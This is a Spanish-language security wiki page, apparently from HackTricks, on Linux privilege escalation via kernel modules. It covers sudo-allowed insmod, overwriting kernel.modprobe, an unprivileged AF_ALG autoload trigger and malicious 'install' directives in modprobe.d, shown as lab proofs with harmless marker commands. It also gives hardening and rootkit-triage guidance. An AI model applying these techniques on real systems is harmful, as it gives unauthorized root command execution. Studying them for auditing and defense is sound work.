# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Módulos del kernel y abuso de modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Errores de configuración de módulos del kernel y de su carga

La compatibilidad con módulos del kernel es un área de gran impacto durante la revisión de escaladas de privilegios en Linux. No consideres que todo mensaje sobre módulos sin firmar sea explotable por sí solo; úsalo para responder preguntas prácticas.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- ¿Puede el usuario actual cargar módulos mediante `sudo`, capacidades o una ruta de una herramienta auxiliar con permisos de escritura?
- ¿Sigue habilitada la carga de módulos?
- ¿Está deshabilitada la aplicación de firmas en los módulos?
- ¿Se puede escribir en los directorios de módulos, los archivos de módulos o las rutas de configuración de `modprobe.d`?<sup>[[16]](#references)</sup>
- ¿Se pueden leer los registros del kernel para confirmar lo ocurrido?

La evaluación inicial rápida comienza con las siguientes comprobaciones del estado de los módulos, las firmas, el registro y el árbol de módulos.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` significa que no se pueden cargar ni descargar módulos, y el valor no se puede restablecer a `0` hasta reiniciar.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` en la línea de comandos del kernel o `CONFIG_MODULE_SIG_FORCE=y` exige módulos con firmas válidas; de lo contrario, es posible que se carguen módulos sin firmar y que el kernel quede marcado como comprometido.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` no impone ninguna restricción a `dmesg`; cuando su valor es `1`, el acceso requiere `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Las rutas con permisos de escritura en `/lib/modules/$(uname -r)/` son peligrosas porque `modprobe` busca en ese árbol y en sus datos de dependencias al cargar módulos.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Cargar un módulo y leer la salida del kernel

Si tienes permiso legítimo para cargar un módulo local, `insmod` inserta el archivo `.ko` exacto que indiques. La función de inicialización del módulo se ejecuta como parte de la carga, y los mensajes escritos con `printk()` se envían al búfer del registro del kernel, que normalmente se lee con `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Un flujo de trabajo de revisión mínimo utiliza `modinfo` para inspeccionar los metadatos, `insmod` y `rmmod` para cargar y retirar un módulo, `lsmod` para confirmar que está cargado y `dmesg` para inspeccionar los registros del kernel.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Si `sudo -l` permite usar `insmod`, `modprobe` o una envoltura que los ejecute, considéralo crítico: `sudo -l` muestra los privilegios del usuario que invoca el comando, y cargar un módulo del kernel requiere `CAP_SYS_MODULE`. Consulta [Capacidades de Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) para ver las vías basadas directamente en capacidades.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>`insmod` permitido por sudo

Una regla de sudo que permite a un usuario ejecutar `insmod` no equivale a permitir el uso de una herramienta administrativa habitual. El código de inicialización del módulo se ejecuta como parte de su inserción, así que la pregunta práctica de la revisión es si este usuario puede elegir o modificar el módulo que se carga.<sup>[[3]](#references)</sup>

El siguiente flujo de revisión genérico repite esas comprobaciones de inspección, carga, estado, registro y retirada para un módulo candidato.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Si el usuario puede proporcionar un archivo `.ko` arbitrario, en una evaluación autorizada debe considerarse que la regla permite comprometer por completo el sistema. Una práctica operativa más segura consiste en no delegar la carga de módulos mediante sudo; si es inevitable, restringe la ruta exacta, la propiedad, los permisos, la política de firmas y el procedimiento de retirada.<sup>[[3]](#references)[[10]](#references)</sup>

A continuación se muestran un código fuente mínimo y un Makefile para un patrón inocuo de compilación de módulos en un laboratorio controlado; la forma `make -C /lib/modules/$(uname -r)/build M=$PWD` sigue el flujo de trabajo kbuild documentado por el kernel para módulos externos.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Compile y cargue módulos solo en un laboratorio autorizado; kbuild compila el módulo externo y los comandos de carga y eliminación invocan las interfaces de módulos del kernel.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Comprobaciones de abuso de `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` indica el ayudante de espacio de usuario que ejecuta el kernel para las solicitudes de carga automática de módulos; este sysctl afecta a la carga automática, no a la inserción explícita de módulos. Si un atacante puede cambiarlo por la ruta de un ejecutable modificable y provocar una solicitud de módulo, ese ayudante se convierte en una vía de ejecución de código con privilegios. Al establecerlo como cadena vacía se desactivan las solicitudes de carga automática; si `CONFIG_STATIC_USERMODEHELPER=y`, un valor no vacío se sustituye por la ruta del ayudante estático integrada en la compilación.<sup>[[1]](#references)</sup>

Compruebe la ruta actual del ayudante mediante la interfaz sysctl del kernel e inspeccione el propietario y los permisos del objetivo.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Compruebe si se puede influir en el sysctl, las reglas de sudo delegadas o las capacidades de archivos.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

El siguiente patrón, solo para laboratorio, cambia la ruta del ayudante y provoca una solicitud documentada de carga automática de módulos; úselo únicamente en un sistema aislado y autorizado.<sup>[[1]](#references)</sup>

En los kernels Linux actuales, no use un ejecutable desconocido como activador genérico: la carga automática heredada de módulos para formatos binarios personalizados se eliminó en Linux 6.14, mientras que la documentación del kernel identifica un tipo de sistema de archivos desconocido como una vía de solicitud de carga automática de módulos.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

En sistemas reforzados, esto debería fallar si los permisos impiden que usuarios sin privilegios escriban en `kernel.modprobe`, si la ruta del ayudante no admite escritura o si la carga automática de módulos está desactivada.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Activador de carga automática AF_ALG sin privilegios

El activador del sistema de archivos anterior usa `mount` con privilegios.<sup>[[1]](#references)</sup> Cuando hay sockets AF_ALG disponibles, un usuario sin privilegios puede, en cambio, enlazar uno a un tipo deliberadamente inexistente.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` solicita entonces `algif-<type>` mediante `request_module()`, que invoca el ayudante de módulos configurado.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Esto sigue funcionando tras la eliminación en Linux 6.14 de la carga automática heredada de módulos por formatos binarios desconocidos.<sup>[[11]](#references)[[17]](#references)</sup> Es de esperar que `bind()` falle porque el tipo no existe; compruebe el efecto secundario del ayudante en lugar del valor devuelto por el socket.<sup>[[17]](#references)[[18]](#references)</sup>

En un laboratorio autorizado, configure primero el ayudante controlado o la regla de `modprobe.d` y, a continuación, active una solicitud sin `sudo` ni `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6 o posterior acepta una tupla de enlace AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Esta vía requiere un socket AF_ALG utilizable y un `kernel.modprobe` no vacío.<sup>[[1]](#references)[[18]](#references)</sup> En los kernels que incluyen `/proc/sys/crypto/af_alg_restrict`, el valor `2` desactiva la creación de sockets AF_ALG; el valor `1` restringe los algoritmos, pero no impide la solicitud de tipo inexistente en `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Un LSM puede rechazar la solicitud de módulo antes de que se invoque el ayudante.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Configuración `modprobe.d` modificable y `sudo modprobe -C`

Antes de resolver un módulo, `modprobe` lee archivos `.conf` de directorios de configuración como `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` y `/lib/modprobe.d`, en orden de prioridad. Un archivo con el mismo nombre en un directorio de mayor prioridad prevalece sobre el archivo de menor prioridad. Y, lo que es más importante, una directiva `install <module> <command>` ejecuta un comando arbitrario de shell **en lugar de** insertar ese módulo. Por lo tanto, una ruta de configuración modificable puede convertirse en ejecución diferida de comandos con las credenciales de un usuario posterior que invoque `modprobe` con privilegios; la aplicación de firmas a módulos del kernel no autentica este comando de espacio de usuario.<sup>[[16]](#references)</sup>

Audite los permisos de directorios y archivos y, después, inspeccione la configuración efectiva. `modprobe -n -v` es seguro para revisar la resolución, ya que el modo de simulación no inserta el módulo ni ejecuta un comando `install`/`remove`. Prefiera `modprobe -c` a la forma heredada `--showconfig`, cuya eliminación después de kmod 36 está prevista en la documentación actual de kmod.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Una regla de sudo sin restricciones para `modprobe` es explotable incluso cuando los archivos `.ko` arbitrarios no pueden superar la verificación de firmas: `-C` selecciona un directorio de configuración controlado por un atacante, desde el cual el proceso iniciado por sudo puede ejecutar un comando `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Si se puede escribir en un directorio `modprobe.d` visible para el auxiliar del kernel, el mismo [activador de carga automática de AF_ALG](#unprivileged-af_alg-autoload-trigger) puede ejecutar inmediatamente una directiva `install algif-htprobe`, sin esperar a que un administrador invoque `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> En un laboratorio autorizado, coloque un comando marcador inocuo en un archivo `.conf` con permisos de escritura, confirme la resolución con `modprobe -n -v algif-htprobe` y, después, ejecute el activador indicado.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` y la aplicación de firmas a los módulos impiden insertar módulos, pero no ejecutar este comando `install` en el espacio de usuario; un `kernel.modprobe` vacío o una ruta AF_ALG bloqueada sí impiden esta vía de carga automática.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Como medida de mitigación, no conceda permisos de sudo para ejecutar `modprobe` sin restricciones de argumentos, asegúrese de que todos los directorios de configuración sean propiedad de root y no permitan escritura, y revise las directivas `install`/`remove` inesperadas. Cuando un procedimiento administrativo de confianza deba omitir esas directivas para un módulo, `modprobe --ignore-install` las ignora para el módulo especificado, pero las dependencias pueden tener sus propios comandos.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Revisión de `/lib/modules` con permisos de escritura

Los directorios de módulos con permisos de escritura pueden permitir sustituir módulos, colocar módulos maliciosos o abusar de la carga automática, según cómo se invoque posteriormente `modprobe`; `modprobe` busca en `/lib/modules/$(uname -r)` y usa sus datos de dependencias para resolver módulos.<sup>[[8]](#references)</sup>

Revise los archivos de módulos y los metadatos de dependencias/alias con permisos de escritura en el árbol de módulos de la versión del kernel activa.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Si encuentra contenido de módulos con permisos de escritura, inspeccione cómo `modprobe` resuelve las dependencias y cómo `modinfo` informa sobre los metadatos de los módulos.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Notas de defensa:

- Asegúrese de que `/lib/modules` pertenezca a `root:root` y que los usuarios no puedan escribir en él.<sup>[[8]](#references)</sup>
- Establezca `kernel.modules_disabled=1` después del arranque, siempre que sea viable desde el punto de vista operativo.<sup>[[1]](#references)</sup>
- Aplique la firma de módulos en los sistemas que requieran módulos cargables.<sup>[[2]](#references)</sup>
- Supervise las escrituras en `/proc/sys/kernel/modprobe`, `/lib/modules` y los directorios de configuración `modprobe.d`, así como la ejecución inesperada de `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Análisis inicial de rootkits basados en módulos

Un módulo malicioso puede interceptar llamadas al sistema, vistas de VFS o `/proc`, rutas de red o comprobaciones de credenciales para ocultar procesos y archivos, redirigir tráfico o interceptar secretos. También puede eliminarse de la lista de módulos que muestra `lsmod`. La persistencia puede provenir de alias o reglas de instalación en `modprobe.d`, de `/etc/modules-load.d`, una unidad de systemd, contenido de initramfs o la sustitución de un archivo `.ko` legítimo. Un resultado normal de `lsmod` es una prueba útil, pero un compromiso a nivel del kernel puede hacer que las listas proporcionadas por el kernel no sean fiables. Correlacione los módulos cargados, los archivos en disco, la configuración de arranque, los registros de carga de módulos y la telemetría externa de confianza.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Revisa nombres de módulos, rutas, dependencias, firmas y tiempos de carga inesperados. Los mensajes de contaminación del kernel y de módulos sin firmar son indicios, no pruebas de un rootkit. Si se sospecha de un rootkit, recopila pruebas desde una imagen o un entorno de recuperación de confianza antes de basarte en la salida del kernel en ejecución. La página de [evaluación de vulnerabilidades del kernel](kernel-vulnerability-assessment.md) aborda la configuración y la exposición de diagnósticos, incluidos tracefs y los objetos BPF fijados.



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Documentación de /proc/sys/kernel/ — Documentación del kernel de Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Servicio de firma de módulos del kernel — Documentación del kernel de Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Página del manual de Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Conceptos básicos de los controladores — Documentación del kernel de Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Registro de mensajes con printk — Documentación del kernel de Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Compilación de módulos externos — Documentación del kernel de Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Página del manual de Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Fusionar la etiqueta 'execve-v6.14-rc1' — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Página del manual de Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Página del manual de Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Revivir la técnica modprobe_path: superar el parche de search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Enlace AF_ALG y solicitud de módulo — Código fuente del kernel de Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Invocación del asistente de módulos — Código fuente del kernel de Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Documentación de Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — documentación del kernel de Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
